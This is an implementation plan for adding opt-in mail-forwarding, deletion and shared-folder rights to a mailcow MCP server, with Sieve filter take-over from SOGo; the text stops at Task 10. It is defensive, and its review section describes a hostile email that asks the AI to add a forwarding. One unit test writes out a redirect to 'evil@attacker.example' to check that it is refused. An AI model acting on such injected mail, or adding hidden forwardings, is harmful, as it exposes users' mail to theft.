# Critical rights and SOGo filter take-over — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Let the user switch on, per application, the critical Sieve/organise rights that the add-on refuses by default (`redirect`/forward, `discard`/`reject`/delete, moving into shared folders), and let the AI take over SOGo's webmail filter rules into its own script without losing forwardings or the automatic reply.

**Architecture:** The permission model is `Grant(permission, filters, contacts)` (config.py). This adds three independent opt-in rights — `forward`, `delete`, `shared` — each a `Grant` boolean, a scope string, an admin env flag (`MCP_ALLOW_FILTER_FORWARD/DELETE/SHARED`, default `true`), a nested sign-in box, and a relaxation of the exact place that refuses the command today. The Sieve parser (`sieve_rules.py`) gains two keyed relaxations: (a) a forbidden command is allowed when its right is granted, with forwarding constrained to literal addresses and ≤10 per script; (b) a forbidden command is allowed with **no** right when the whole rule is byte-for-byte identical (ignoring spaces, line ends, comments) to a rule in SOGo's `sogo` script or in the currently active script — this is what makes take-over possible. A new tool `take_over_sogo_rules` copies `sogo` verbatim into a new inactive script; `activate_sieve_script` demands a stated choice (`decision_needed` → `sogo_rules`) before the AI's script replaces SOGo's.

**Tech Stack:** Python 3.13, `uv`, pytest, `ruff`, `mypy --strict`. MCP over stateless Streamable HTTP. ManageSieve via `mailcow_mcp.mail.sieve`. No new runtime dependency.

**Spec:** `docs/superpowers/specs/2026-12-26-sogo-rules-design.md` (approved 2026-12-26). Extends `docs/superpowers/specs/2026-12-25-sieve-filters-design.md`.

## Global Constraints

- **Off by default at the connection.** No existing connection ever gains a critical right through an update. A right exists on a connection only if its box was ticked at sign-in; tokens carry scopes, capped to the admin maximum (`Grant.limited`).
- **Admin flags default `true`** (`MCP_ALLOW_FILTER_FORWARD`, `MCP_ALLOW_FILTER_DELETE`, `MCP_ALLOW_SHARED_FOLDERS`). A flag only decides whether the **box is shown**. `false` ⇒ box absent and existing connections lose the right (same semantics as `MCP_ALLOW_FILTERS`/`MCP_ALLOW_CONTACTS`).
- **A granted `forward` right is pinned to targets set at sign-in.** When the box is ticked the user lists one or more destination addresses; the right carries them (`Grant.forward_to`). A `redirect` is accepted only to a **listed** address, written out literally (never a variable — `variables` stays refused for everyone). A ticked box with **no** valid address grants nothing (the right is dropped). At most **10** `redirect` actions in one script, each to a listed target. The result of `put`/`activate` names each **new** forwarding address and says when **no copy stays** in the mailbox (`redirect` without `:copy` and without a sibling `keep`/`fileinto`). Forwarding tools keep `destructive_hint=True`.
- **The listed forward targets are PII and are never logged** (the forwarding event logs a count only) and never leave the sign-in page except as part of the connection's own grant. Confirm no code path writes raw scopes/targets to the log.
- **Taking over an existing SOGo forwarding needs neither the right nor a listed target** — the identical-rule exception (Phase B) accepts it because it is byte-identical to a rule in `sogo`, which only the user can author. The allow-list constrains only *new* forwardings the AI writes.
- **The identical-rule exception never applies to `variables`, `encoded-character`, `include`, `pipe`, `execute`, `addheader`, `deleteheader`, `notify`.** These change the meaning of the rest of the script, so they are refused even when granted and even when identical.
- **A "rule"** = one `if` with all its `elsif`/`else`, **or** an unbroken run of commands outside any `if`. **Identical** = same words, strings and order; only spaces, line ends and comments may differ.
- **`sogo` is never written.** The way back is always to activate `sogo`. `take_over_sogo_rules` copies it and does not activate.
- **The log never carries an address, subject or script text.** A forwarding change logs a **count**, not the address (`logging.py` `_FIELDS` allowlist enforces this).
- **No new app-password protocol.** `forward`/`delete` need the `filters` right (Sieve); `shared` needs `ORGANISE`. Sign-in verification adds no new probe.
- **CSP:** the sign-in page hashes its inline script (`templates.py` `_hash`). Any change to `_SCRIPT`/the box set must keep the emitted hash in step, or the page breaks. There is a test for this.
- German and English UI strings stay in step: every new box/label needs both `TEXTS["en"]` and `TEXTS["de"]`, using the page's established German terms.

## Review Focus

- **A hostile mail that asks the AI to add or re-point a forwarding.** Without `forward`: refused unless byte-identical to an existing rule. With `forward`: allowed only to an address the user **listed at sign-in** (`forward_to`); a `redirect` to any other address is refused even with the right. The result must name the new address and the "no copy stays" case, and the ≤10 limit must hold. Test in Task 3, Task 6 (parse) and Task 15 (e2e).
- **`variables` as a bypass.** A rule that is "identical" but contains `variables`/`encoded-character`/`include` must still be refused; a `redirect "${x}"` must be refused even with `forward`. Test in Task 3 and Task 9.
- **Rule comparison fooled by whitespace/comments/reordering.** Two rules equal only if same tokens+order; a changed address, condition, missing `keep`, or reordered commands makes them different. Test in Task 8.
- **Old connections after the update.** A connection created before this release, or whose scopes lack the new right, must be refused the command exactly as today. Test in Task 2 and Task 6.
- **`taken_over` accepted only when complete.** `activate` with `sogo_rules=taken_over` must reject unless **every** rule of `sogo` is present in the new script; `switch_off` must name how many stop. Test in Task 11.

---

## File Structure

- `src/mailcow_mcp/config.py` — `Permission`, `Grant` (+ `forward`/`delete`/`shared`), scope constants, `Settings` admin flags, `max_grant`.
- `src/mailcow_mcp/tools/access.py` — `Tool` gating (`allowed`), `require`/`_denied` messages.
- `src/mailcow_mcp/mail/sieve_rules.py` — grant-keyed relaxation, forwarding constraints/count, rule capture (`rules()`), identical-rule exception in `check_script`.
- `src/mailcow_mcp/tools/filters.py` — thread the grant into `_check`; result naming; `take_over_sogo_rules`; `activate_sieve_script` decision flow; `list_sieve_scripts` comparison.
- `src/mailcow_mcp/mail/imap.py` + `src/mailcow_mcp/tools/organise.py` — wire `shared` into the move tools.
- `src/mailcow_mcp/signin/{templates.py,page.py,method.py}` — nested boxes, parse, the "Manage filters" hint.
- `src/mailcow_mcp/logging.py` — forwarding-change event + fields.
- `src/mailcow_mcp/tools/results.py` — new result shapes (`Decision`, take-over result, comparison fields).
- `docs/` + `README.md` + `CHANGELOG.md` — rights, take-over, Sieve programs; fix stale contacts line.
- Tests: `tests/unit/test_{config,tools_access,sieve_rules,tools_filters,signin_templates,signin_page,logging,organise}.py`; `tests/integration/test_{filters,sieve_compare}.py` + new `test_sogo_rules.py`.

---

## PHASE A — Critical rights (opt-in)

### Task 1: The three rights in the permission model

**Files:**
- Modify: `src/mailcow_mcp/config.py` (scope constants near L39; `Grant` L43-72; `Settings` fields L196-219; `from_env` L231-260; `max_grant` L227)
- Modify: `src/mailcow_mcp/logging.py` (`_FIELDS` startup `settings` event, allow the three flag fields)
- Test: `tests/unit/test_config.py`

**Interfaces:**
- Consumes: existing `Grant(permission, filters=False, contacts=False)`, `_boolean(env, name, default)`.
- Produces:
  - `Grant(permission, filters=False, contacts=False, forward=False, delete=False, shared=False, forward_to=())` — `forward_to: tuple[str, ...]` the lower-cased, de-duplicated allowed forwarding targets.
  - `Grant.scopes` adds `"mail:filters:forward"`, `"mail:filters:delete"`, `"mail:shared"` when set, and **one `"forward-to:<address>"` token per target** (addresses contain no space, so they are valid scope tokens; this reuses the existing token persistence — no new store).
  - `Grant.from_scopes(scopes)` recognises them; it reads every `forward-to:` token into `forward_to`. `forward`/`delete` require `filters` in the same grant; `shared` requires `permission >= ORGANISE`; **`forward` requires a non-empty `forward_to`** (drop the right otherwise, and drop stray `forward-to:` tokens when `forward` is absent).
  - `Grant.limited(maximum)` ANDs each new bool with the maximum's and keeps `forward_to` only when `maximum.forward` (the admin flag gates whether forwarding is offered at all; the admin does not set the addresses — the user does).
  - `Settings.allow_forward/allow_delete/allow_shared: bool` (default `True`), from `MCP_ALLOW_FILTER_FORWARD/MCP_ALLOW_FILTER_DELETE/MCP_ALLOW_SHARED_FOLDERS`.
  - `Settings.max_grant` returns `Grant(max_permission, allow_filters, contacts_active, forward=allow_forward and allow_filters, delete=allow_delete and allow_filters, shared=allow_shared and max_permission>=ORGANISE)` — `forward_to` stays empty on the maximum (it is not an admin setting; `limited` only checks the `forward` bool).

- [ ] **Step 1: Failing test for the scopes round-trip and dependencies**

```python
# tests/unit/test_config.py
from mailcow_mcp.config import Grant, Permission

def test_forward_and_delete_scopes_round_trip():
    g = Grant(Permission.SEND, filters=True, forward=True, delete=True,
              forward_to=("a@b.example",))
    assert "mail:filters:forward" in g.scopes
    assert "forward-to:a@b.example" in g.scopes
    assert "mail:filters:delete" in g.scopes
    assert Grant.from_scopes(g.scopes) == g

def test_forward_requires_filters_and_a_target():
    # no mail:filters -> forward dropped
    assert Grant.from_scopes(("mail:read", "mail:filters:forward", "forward-to:a@b.example")).forward is False
    # filters but no target -> forward dropped
    g = Grant.from_scopes(("mail:read", "mail:filters", "mail:filters:forward"))
    assert g.forward is False and g.forward_to == ()
    # filters + target -> granted
    g2 = Grant.from_scopes(("mail:read", "mail:filters", "mail:filters:forward", "forward-to:a@b.example"))
    assert g2.forward is True and g2.forward_to == ("a@b.example",)

def test_shared_requires_organise():
    assert Grant.from_scopes(("mail:read", "mail:shared")).shared is False
    assert Grant.from_scopes(("mail:read", "mail:organise", "mail:shared")).shared is True
```

- [ ] **Step 2: Run, verify failures** — `uv run python -m pytest tests/unit/test_config.py -k "forward or delete or shared" -v` → FAIL (unexpected kwargs / scopes absent).

- [ ] **Step 3: Implement** — add the scope constants, extend the `Grant` dataclass and its `scopes`/`from_scopes`/`limited`, then `Settings` fields, `from_env` (`allow_forward=_boolean(env, "MCP_ALLOW_FILTER_FORWARD", True)` etc.), and `max_grant`. In `from_scopes`, after assembling, drop `forward`/`delete` unless `filters` and drop `shared` unless `permission >= Permission.ORGANISE`.

- [ ] **Step 4: Admin-flag test**

```python
def test_admin_flags_default_true_and_gate_max_grant(monkeypatch):
    from mailcow_mcp.config import Settings
    monkeypatch.delenv("MCP_ALLOW_FILTER_FORWARD", raising=False)
    s = Settings.from_env({"MAILCOW_HOSTNAME": "mail.example", "MCP_ALLOW_FILTERS": "true"})
    assert s.allow_forward is True and s.max_grant.forward is True
    s2 = Settings.from_env({"MAILCOW_HOSTNAME": "mail.example", "MCP_ALLOW_FILTERS": "false"})
    assert s2.max_grant.forward is False  # forward needs filters
```

- [ ] **Step 5: Logging allowlist + run** — add `allow_forward`/`allow_delete`/`allow_shared` to the `settings`-event field list in `logging.py` `_FIELDS`. Run `uv run python -m pytest tests/unit/test_config.py tests/unit/test_logging.py -v`.

- [ ] **Step 6: Commit** — `git commit -am "feat: forward, delete and shared rights in the permission model"`

---

### Task 2: Tool gating for the three rights

**Files:**
- Modify: `src/mailcow_mcp/tools/access.py` (`Tool` dataclass L780-806; `allowed` L803; `require`/`_denied` L130-154)
- Test: `tests/unit/test_tools_access.py`

**Interfaces:**
- Consumes: `Grant` from Task 1; `Tool(..., permission, filters, contacts, changes)`.
- Produces: `Tool(..., forward=False, delete=False, shared=False)`; `Tool.allowed(grant)` also requires `grant.forward`/`delete`/`shared` when the tool sets them; `_denied` names the matching admin flag (`MCP_ALLOW_FILTER_FORWARD` etc.) in its message. (Most tools set none of these; they are threaded through `_check` in Task 3/4, not per-tool, because the right gates *script content*, not whole tools. `shared` is the exception and gates the move tools — Task 5.)

- [ ] **Step 1: Failing test** — a `Tool` with `shared=True` is refused unless `grant.shared`:

```python
# tests/unit/test_tools_access.py
from mailcow_mcp.tools.access import Tool
from mailcow_mcp.config import Grant, Permission

def test_shared_tool_needs_the_shared_grant():
    t = Tool(name="x", title="x", description="", permission=Permission.ORGANISE,
             shared=True, arguments=..., result=..., run=...)  # minimal per existing test helpers
    assert t.allowed(Grant(Permission.ORGANISE, shared=True)) is True
    assert t.allowed(Grant(Permission.ORGANISE)) is False
```
(Use the existing test's `Tool` construction helper if one exists; match its required fields.)

- [ ] **Step 2: Run, verify fail** — `uv run python -m pytest tests/unit/test_tools_access.py -k shared -v`.
- [ ] **Step 3: Implement** the three optional flags on `Tool`, extend `allowed`, and extend `_denied`’s setting lookup so a refusal names the right flag.
- [ ] **Step 4: Denied-message test** — assert `require` raises `ToolError("permission_denied", …)` whose message names `MCP_ALLOW_SHARED_FOLDERS` when a shared tool is called without the grant.
- [ ] **Step 5: Run full file** — `uv run python -m pytest tests/unit/test_tools_access.py -v`.
- [ ] **Step 6: Commit** — `git commit -am "feat: gate tools on the forward, delete and shared rights"`

---

### Task 3: Parser relaxation and forwarding constraints

**Files:**
- Modify: `src/mailcow_mcp/mail/sieve_rules.py` (`check_script` L738; `available` L711; `_refuse_word` L678; `_read_requirements` L439; `ALLOWED_EXTENSIONS` L42; `_REFUSED_WORDS`/`_NEEDS` L211-216; `_Parser` L400)
- Test: `tests/unit/test_sieve_rules.py`

**Interfaces:**
- Consumes: `_Parser`, `_refuse`, `Available`.
- Produces:
  - `check_script(text, folders, *, may_send, allow_delete=False, forward_to=(), known_rules=())` — `forward_to` is the allowed-target tuple (empty ⇒ no forwarding allowed by right; that is how "no `forward` right" is expressed). The `known_rules` parameter is implemented in Task 9; add it now with default `()` so the signature is stable.
  - `available(offered, *, may_send, allow_delete=False, can_forward=False) -> Available` — `can_forward` (bool) only decides whether `redirect` appears as allowed vs refused in the capability list; the per-address check lives in `check_script`.
  - `_Parser.__init__(self, script, *, stored=False, allow_delete=False, forward_to=(), known_rules=())`.
  - `_Parser` records `self.forwards: list[tuple[int, str, bool]]` — `(line, address, copy_stays)` per `redirect`; `address` is the literal string argument; `copy_stays` is True when the same rule has a `keep`/`fileinto` or the `redirect` has `:copy`.
  - Relaxation rule for `redirect`: accepted iff its literal `address` is in `forward_to`. A `redirect` whose argument is not a literal string (e.g. a variable) is refused regardless (and `variables` is already refused at `require`). A `redirect` to a literal not in `forward_to` is refused with a reason that does **not** echo the address.
  - New refusal reasons: `"this filter forwards to an address that was not allowed for this connection."`, `"this filter may delete or reject mail, which this connection is not allowed to do."`, `"at most 10 forwardings are allowed in one filter."`, `"a forwarding address must be written out, not built from a variable."`

- [ ] **Step 1: Failing tests (the behaviour grid)**

```python
# tests/unit/test_sieve_rules.py
import pytest
from mailcow_mcp.mail.sieve_rules import check_script, ScriptRefused

REDIR = 'require ["copy"];\nif header :contains "subject" "x" { redirect :copy "a@b.example"; }\n'
REDIR_NOCOPY = 'if header :contains "subject" "x" { redirect "a@b.example"; }\n'
LISTED = ("a@b.example",)

def test_redirect_refused_with_no_target_list():
    with pytest.raises(ScriptRefused):
        check_script(REDIR, frozenset(), may_send=True)  # forward_to=() -> refused

def test_redirect_allowed_only_to_a_listed_target():
    check_script(REDIR, frozenset(), may_send=True, forward_to=LISTED)  # no raise
    with pytest.raises(ScriptRefused):   # not on the list
        check_script('if true { redirect "evil@attacker.example"; }\n',
                     frozenset(), may_send=True, forward_to=LISTED)

def test_redirect_from_a_variable_is_refused_even_when_listed():
    bad = 'require ["variables"];\nset "x" "a@b.example";\nif true { redirect "${x}"; }\n'
    with pytest.raises(ScriptRefused):
        check_script(bad, frozenset(), may_send=True, forward_to=LISTED)

def test_at_most_ten_forwardings():
    addrs = tuple(f"a{i}@b.example" for i in range(11))
    many = "".join(f'if header :contains "subject" "{i}" {{ redirect "{a}"; }}\n'
                    for i, a in enumerate(addrs))
    with pytest.raises(ScriptRefused):   # all listed, but 11 > 10
        check_script(many, frozenset(), may_send=True, forward_to=addrs)

def test_discard_and_reject_need_delete_right():
    with pytest.raises(ScriptRefused):
        check_script('if true { discard; }\n', frozenset(), may_send=True)
    check_script('if true { discard; }\n', frozenset(), may_send=True, allow_delete=True)
```

- [ ] **Step 2: Run, verify fail** — `uv run python -m pytest tests/unit/test_sieve_rules.py -k "redirect or forward or ten or discard" -v`. Expect `redirect`/`discard` to raise today, so the "allowed_with_forward" cases fail.

- [ ] **Step 3: Implement.** Thread `forward_to`/`allow_delete` into `_Parser`. When the parser reaches a `redirect`: read its argument; if it is not a literal string → `_refuse` (not built from a variable); capture `(line, address, copy_stays)`; if `address not in forward_to` → `_refuse` with the "not allowed for this connection" reason (do not echo the address). For `discard`/`reject`/`ereject`: accept only when `allow_delete` (and permit `reject`/`ereject` extensions in `_read_requirements` when `allow_delete`); otherwise refuse as today. In `available()`, remove `redirect` from `refused` when `can_forward`, and `discard`/`reject`/`ereject` when `allow_delete`. After parsing, if `len(self.forwards) > 10` → `_refuse`. `variables` stays refused at `_read_requirements`, so a `${x}` script never reaches the literal check — keep that and cover it with the test.

- [ ] **Step 4: "no copy stays" detection test**

```python
def test_forwards_report_whether_a_copy_stays():
    from mailcow_mcp.mail.sieve_rules import read_forwards  # new helper
    assert read_forwards(REDIR) == [("a@b.example", True)]      # :copy
    assert read_forwards(REDIR_NOCOPY) == [("a@b.example", False)]
```
Add a module helper `read_forwards(text) -> list[tuple[str, bool]]` (address, copy_stays) built from the parser's `forwards` + captured addresses — used by filters.py in Task 4 to name new addresses. Addresses come only from literal strings.

- [ ] **Step 5: Run the whole file** — `uv run python -m pytest tests/unit/test_sieve_rules.py -v` (must stay green on every existing refusal test).
- [ ] **Step 6: Commit** — `git commit -am "feat: allow redirect and delete in a script when the right is granted"`

---

### Task 4: filters.py threads the grant and names new forwardings

**Files:**
- Modify: `src/mailcow_mcp/tools/filters.py` (`_check` L98; `_may_send` L94; `put_sieve_script` L264; `activate_sieve_script` L319; `get_sieve_capabilities` L240)
- Modify: `src/mailcow_mcp/tools/results.py` (extend the put/activate result with `new_forwardings: tuple[str, ...]` and `no_copy: bool`)
- Test: `tests/unit/test_tools_filters.py`

**Interfaces:**
- Consumes: `call.grant` (now carries `forward`/`delete`/`forward_to`), `read_forwards` (Task 3), `check_script`/`available` new kwargs.
- Produces: `_check(call, script)` passes `forward_to=call.grant.forward_to, allow_delete=call.grant.delete`; `get_sieve_capabilities` passes `can_forward=call.grant.forward, allow_delete=call.grant.delete` to `available`. `put`/`activate` results carry `new_forwardings` (addresses in the stored script that were **not** in the previously stored text of that name) and `no_copy` (any new forwarding whose copy does not stay). Because every accepted target is already on the user's list, `new_forwardings` can only contain listed addresses.

- [ ] **Step 1: Failing test** over the SDK client (mirror existing `test_tools_filters.py` style): a connection **with** `forward` can `put` a script containing `redirect`, and the result lists the new address and the `no_copy` flag; a connection **without** `forward` gets `permission`/refusal.

```python
def test_put_with_forward_names_the_new_address(forward_client):
    r = forward_client.call("put_sieve_script",
        name="ai", script='if header :contains "subject" "x" { redirect "a@b.example"; }')
    assert r["new_forwardings"] == ["a@b.example"]
    assert r["no_copy"] is True
```
(Define `forward_client` beside the file's existing client fixtures, granting `mail:filters` + `mail:filters:forward` + `forward-to:a@b.example`.)

- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** the threading and the diff (`read_forwards(new)` minus `read_forwards(old)` by address; `old` from `session.get(name)` when `replace`, else none). Keep `destructive_hint=True` on put/activate (already set).
- [ ] **Step 4: Refusal test** — a client without the right gets the Task-3 refusal message, not a traceback; capabilities for that client list `redirect` under `refused`.
- [ ] **Step 5: Run** `uv run python -m pytest tests/unit/test_tools_filters.py -v`.
- [ ] **Step 6: Commit** — `git commit -am "feat: name new forwardings in the filter result and honour the forward right"`

---

### Task 5: Wire the shared right into the move tools

**Files:**
- Modify: `src/mailcow_mcp/mail/imap.py` (the two `raise SharedFolder(...)` sites L1312, L1622; thread an `allow_shared` flag to the move method)
- Modify: `src/mailcow_mcp/tools/organise.py` (the move tool passes `call.grant.shared`)
- Test: `tests/unit/test_organise.py` (and `tests/unit/test_mail_imap.py` if the raise is unit-tested there)

**Interfaces:**
- Consumes: `call.grant.shared`; the move entry point in `imap.py`.
- Produces: the move method takes `allow_shared: bool`; when `True` it does **not** raise `SharedFolder` for a shared target (L1312) nor for a shared source (L1622). When `False`, behaviour is exactly as today.

- [ ] **Step 1: Failing test** — moving into a shared folder succeeds with `shared` and is refused without it (use the existing imap test harness / fakes that already exercise `SharedFolder`).
- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** — thread `allow_shared` from `organise.py` through `Call`/`Mailboxes` to the imap move; guard the two raises.
- [ ] **Step 4: Regression test** — without the grant, both raises still fire; the own-folder move is unaffected.
- [ ] **Step 5: Run** `uv run python -m pytest tests/unit/test_organise.py -v` (+ imap tests).
- [ ] **Step 6: Commit** — `git commit -am "feat: allow moving into and out of shared folders with the shared right"`

---

### Task 6: Sign-in boxes for the three rights

**Files:**
- Modify: `src/mailcow_mcp/signin/templates.py` (`SignInPage` fields L537; `_permissions` extra-box list L707-710; `_choice` L720; `TEXTS` L38-329; `_may` L494; data-labels L570-573; `_SCRIPT`/box-watch list L377; `_hash` L403/L435; `_box_is_wrong` L603)
- Modify: `src/mailcow_mcp/signin/page.py` (`_grant` L72-86; `_TICKS` L37; `page()` L123 passing `allow_forward`/`allow_delete`/`allow_shared`; `sign_in` L171 `replace(... forward=, delete=, shared=)`)
- Modify: `src/mailcow_mcp/signin/method.py` (`verify` L91 — no new probe; ensure a sub-right is dropped if its parent is not granted)
- Test: `tests/unit/test_signin_templates.py`, `tests/unit/test_signin_page.py`

**Interfaces:**
- Consumes: `Settings.max_grant` and the `allow_*` flags (Task 1).
- Produces: three nested checkboxes — `forward` and `delete` shown indented under the **filters** box (only when `allow_filters`), `shared` under the **organise** level — each with a one-sentence risk. The **forward** box carries a text input (`name="forward_to"`) for the allowed destination address(es), one per line or comma-separated, shown/enabled only while the forward box is ticked. `_grant` recognises `"forward"`, `"delete"`, `"shared"` POST values (all under the multi-valued `permission` field), each gated by the matching `maximum.*` and by its parent being granted in the same submission; it parses `forward_to`, validates each entry as an email address (reuse the address check the send path already uses — find it; do not invent a regex), lower-cases and de-duplicates. **If `forward` is ticked but no valid address is given, the forward right is dropped** (and the page re-renders with an error on the forward box via `_box_is_wrong`). The targets are placed in `Grant.forward_to`; `SignInPage` must not echo submitted addresses into the page except back into the same input on a re-render.

- [ ] **Step 1: Failing render test** — `SignInPage(..., allow_filters=True, allow_forward=True)` renders a checkbox `id="forward"` with its help text in both languages, nested under filters; with `allow_forward=False` the box is absent.
- [ ] **Step 2: Failing parse test**

```python
# tests/unit/test_signin_page.py  (form() = the file's existing form-builder; extend it to take forward_to)
def test_grant_parses_forward_with_a_target():
    from mailcow_mcp.signin.page import _grant
    maximum = Grant(Permission.SEND, filters=True, forward=True)
    g = _grant(form(permission=["filters", "forward"], forward_to="a@b.example"), maximum)
    assert g.forward is True and g.forward_to == ("a@b.example",)

def test_forward_without_a_target_is_dropped():
    from mailcow_mcp.signin.page import _grant
    maximum = Grant(Permission.SEND, filters=True, forward=True)
    g = _grant(form(permission=["filters", "forward"], forward_to="  "), maximum)
    assert g.forward is False and g.forward_to == ()

def test_forward_without_parent_filters_is_dropped():
    from mailcow_mcp.signin.page import _grant
    maximum = Grant(Permission.SEND, filters=True, forward=True)
    g = _grant(form(permission=["forward"], forward_to="a@b.example"), maximum)
    assert g.forward is False
```
(Reuse the file's existing form helper; extend it to carry the `forward_to` field.)

- [ ] **Step 3: Run, verify fail.**
- [ ] **Step 4: Implement** — add the fields and the extra-box entries, the `TEXTS` strings (en + de: `forward`, `forward_help`, `delete`, `delete_help`, `shared`, `shared_help`, `may_forward`, `may_delete`, `may_shared`), the data-labels, and extend the inline `_SCRIPT` box-watch list so the summary updates live. Update `_grant` and `_TICKS`. In `page()`/`sign_in`, thread the three flags. Recompute the CSP hash (the existing hash test will tell you the expected value).
- [ ] **Step 5: CSP + full-file run** — `uv run python -m pytest tests/unit/test_signin_templates.py tests/unit/test_signin_page.py -v`. The script-hash test must pass (update the stored expected hash in the test only if the test is written to assert a literal; otherwise it derives it).
- [ ] **Step 6: Commit** — `git commit -am "feat: sign-in boxes for the forward, delete and shared rights"`

---

### Task 7: Log a forwarding change by count

**Files:**
- Modify: `src/mailcow_mcp/logging.py` (`_FIELDS` L70-104; if needed an `Outcome`/event-name literal)
- Modify: `src/mailcow_mcp/tools/filters.py` (emit the event from `put`/`activate` when `new_forwardings` is non-empty)
- Test: `tests/unit/test_logging.py`, `tests/unit/test_tools_filters.py`

**Interfaces:**
- Produces: `log_event("forwarding_added", connection=<id>, mailbox=<mailbox>, count=<n>)` — **never** an address. Add `forwarding_added` to the permitted event names and ensure `count` is already allowed (it is, used by `tool_call`). No new field holding an address.

- [ ] **Step 1: Failing test** — after a `put` that adds two forwardings, exactly one `forwarding_added` line is emitted with `count=2` and no address/script substring. Assert over captured stdout as `test_logging.py`/e2e do.
- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** — emit from the `put`/`activate` closures after a successful change; derive `count` from `len(new_forwardings)`.
- [ ] **Step 4: Allowlist negative test** — `log_event("forwarding_added", address="a@b")` raises `ValueError` (address is not an allowed field).
- [ ] **Step 5: Run** both files.
- [ ] **Step 6: Commit** — `git commit -am "feat: log a forwarding change by count, never the address"`

---

## PHASE B — Taking over SOGo's rules

### Task 8: Capture rules and compare them

**Files:**
- Modify: `src/mailcow_mcp/mail/sieve_rules.py` (`_Parser` L400 — record rule spans; new module function `rules(text) -> tuple[Rule, ...]`; `Rule` dataclass)
- Test: `tests/unit/test_sieve_rules.py`

**Interfaces:**
- Produces:
  - `@dataclass(frozen=True) class Rule: key: tuple[str, ...]` — the normalised token sequence of one rule (words and string literals in order; spaces/line-ends/comments dropped). `__eq__`/`__hash__` by `key`.
  - `rules(text) -> tuple[Rule, ...]` — splits a parsed script into rules: each top-level `if` (+ its `elsif`/`else` chain) is one rule; a maximal run of top-level commands outside any `if` is one rule. Built from the existing tokeniser so it refuses nothing new (parse errors propagate as `ScriptRefused`).
  - `rules()` carries, per rule, `forbidden: frozenset[str]` (the refused words it contains) for the Task 9 check.

- [ ] **Step 1: Failing tests**

```python
def test_rules_ignore_spaces_and_comments():
    from mailcow_mcp.mail.sieve_rules import rules
    a = 'if header :contains "s" "x" {\n  fileinto "A";\n}\n'
    b = '# c\nif header :contains "s"   "x" { fileinto "A"; }  # tail\n'
    assert rules(a) == rules(b)

def test_a_changed_address_is_a_different_rule():
    a = 'if true { redirect "a@b.example"; }\n'
    b = 'if true { redirect "c@d.example"; }\n'
    assert rules(a) != rules(b)

def test_reordered_commands_differ():
    a = 'if true { fileinto "A"; keep; }\n'
    b = 'if true { keep; fileinto "A"; }\n'
    assert rules(a) != rules(b)

def test_a_run_of_top_level_commands_is_one_rule():
    assert len(rules('keep;\nstop;\n')) == 1
    assert len(rules('if true { keep; }\nif false { stop; }\n')) == 2
```

- [ ] **Step 2: Run, verify fail** (`rules` undefined).
- [ ] **Step 3: Implement** — have `_Parser` emit rule boundaries while it already walks tokens; normalise by taking the `_Token` text stream per rule, dropping comment/whitespace kinds. A `redirect`/`discard`/etc. inside a rule adds to that rule's `forbidden`.
- [ ] **Step 4: Property test** — random whitespace/comment reinsertion into a fixed script leaves `rules()` unchanged (small loop, fixed seed).
- [ ] **Step 5: Run file** — `uv run python -m pytest tests/unit/test_sieve_rules.py -v`.
- [ ] **Step 6: Commit** — `git commit -am "feat: capture Sieve rules and compare them ignoring layout"`

---

### Task 9: The identical-rule exception

**Files:**
- Modify: `src/mailcow_mcp/mail/sieve_rules.py` (`check_script` — use `known_rules` added in Task 3; the `_refuse_word` path for a forbidden word)
- Test: `tests/unit/test_sieve_rules.py`

**Interfaces:**
- Consumes: `rules()`/`Rule` (Task 8); `check_script(..., known_rules: tuple[Rule, ...] = ())`.
- Produces: during `check_script`, a rule that contains a forbidden command **and** is not permitted by a granted right is accepted **iff** an identical `Rule` (same `key`) is in `known_rules` — **except** when the rule contains any of `variables`, `encoded-character`, `include`, `pipe`, `execute`, `addheader`, `deleteheader`, `notify`, which are refused regardless. The exception covers `redirect`, `discard`, `reject`, `ereject`, `fileinto :create`, a `vacation` without Send, a `fileinto` to a missing folder, and a rule above the header-term limit.

- [ ] **Step 1: Failing tests**

```python
def test_identical_redirect_is_accepted_from_known_rules():
    from mailcow_mcp.mail.sieve_rules import check_script, rules
    sogo = 'if header :contains "subject" "x" { redirect "a@b.example"; }\n'
    known = rules(sogo)
    check_script(sogo, frozenset(), may_send=True, known_rules=known)  # no raise, no forward right

def test_a_one_character_change_breaks_the_exception():
    from mailcow_mcp.mail.sieve_rules import check_script, rules, ScriptRefused
    known = rules('if header :contains "subject" "x" { redirect "a@b.example"; }\n')
    changed = 'if header :contains "subject" "x" { redirect "a@b.EXAMPLE"; }\n'
    with pytest.raises(ScriptRefused):
        check_script(changed, frozenset(), may_send=True, known_rules=known)

def test_variables_rule_is_refused_even_if_identical():
    from mailcow_mcp.mail.sieve_rules import check_script, rules, ScriptRefused
    src = 'require ["variables"];\nif true { redirect "${x}"; }\n'
    with pytest.raises(ScriptRefused):
        check_script(src, frozenset(), may_send=True, known_rules=rules(src))
```

- [ ] **Step 2: Run, verify fail.**
- [ ] **Step 3: Implement** — when `_refuse_word` is about to refuse a forbidden word, if the current rule's `Rule` is in `known_rules` and the rule holds none of the never-exception extensions, accept it; otherwise refuse as today. (`variables` is still refused at `_read_requirements`, so a `${x}` script never reaches here — keep that path and add the test.)
- [ ] **Step 4: Scope test** — `fileinto :create` and a missing-folder `fileinto` are accepted from `known_rules` but refused otherwise.
- [ ] **Step 5: Run file + the whole sieve suite** — `uv run python -m pytest tests/unit/test_sieve_rules.py tests/unit/test_sieve_regex.py -v`.
- [ ] **Step 6: Commit** — `git commit -am "feat: accept a forbidden rule when it is identical to a known one"`

---

### Task 10: take_over_sogo_rules

**Files:**
- Modify: `src/mailcow_mcp/tools/filters.py` (new tool + registration in `TOOLS` L416-546)
- Modify: `src/mailcow_mcp/tools/results.py` (take-over result shape)
- Test: `tests/unit/test_tools_filters.py`

**Interfaces:**
